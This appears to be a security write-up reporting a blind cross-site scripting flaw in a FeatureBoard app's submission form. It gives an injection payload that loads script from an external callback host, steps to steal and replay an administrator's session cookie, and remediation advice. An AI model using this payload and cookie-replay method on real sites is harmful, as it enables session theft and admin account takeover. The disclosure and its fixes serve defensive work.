## Title
Blind XSS - FeatureBoard

## Description
**Affected URL:** https://featureboard.pwnedbox.site/

**Affected Parameter / Field:** `Feature title`, `What would you like to see?`, and `Your name` (Feature Request Submission Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists across multiple input fields (**Feature title**, **What would you like to see?**, and **Your name**) of the public feature submission form (`https://featureboard[.]pwnedbox.site/#submit`). While the public feature board HTML-encodes the title, user-supplied input submitted in the request is stored in the backend database and rendered unescaped inside the administrative request detail page (`/admin/view.php?id=<ID>`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<sCRipT src=...>`) that executes automatically when an administrator reviews the feature request—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://featureboard[.]pwnedbox.site/#submit`, select a **Category**, enter a valid **Email**, and insert `'"><sCRipT src="https://xss[.]report/c/{account_name}"></sCRipT>` into **Feature title**, **What would you like to see?**, and **Your name**, then submit the idea.
2. Log in to the **FeatureBoard Admin** portal (`https://featureboard[.]pwnedbox.site/admin/index.php`) and open the submitted request in the **Feedback inbox** (`/admin/view.php?id=4`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately, capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`7b8373a63519cd3112f79b7508b8e2cf`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://featureboard[.]pwnedbox.site/admin/index.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit feature request form with payload in input fields on https://featureboard.pwnedbox.site/**

<img width="1600" height="813" alt="image" src="https://github.com/user-attachments/assets/bd7874df-b78f-4eef-b6cf-75aec244b7a7" />


**2. Log in as admin and view the submitted request**

<img width="1600" height="796" alt="image" src="https://github.com/user-attachments/assets/879dd261-2244-4118-a3a9-a7b98c8d27e2" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1600" height="829" alt="image" src="https://github.com/user-attachments/assets/3f1fe2e8-a834-4229-8cf0-2aca26a9afdc" />


**4. Use cookie of admin in normal user's browser session**

<img width="1600" height="758" alt="image" src="https://github.com/user-attachments/assets/5f50cb16-25eb-43bb-b80b-ca2339fe8c40" />


**5. Observe admin account takeover**

<img width="1600" height="756" alt="image" src="https://github.com/user-attachments/assets/f042db92-0d89-452a-820b-a45bbbbf20d1" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** without needing prior credentials or user interaction beyond normal administrative workflow (reviewing incoming customer feature requests). Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged admin workspace sessions.
* View, modify, update statuses, or delete all customer feature requests, votes, and discussions.
* Deface the board or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Apply Consistent Output Encoding:** Encode all user-supplied feature submission fields (`Feature title`, `What would you like to see?`, `Your name`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`)—matching the encoding already applied on the public board—before rendering them inside `/admin/view.php` and `/admin/index.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
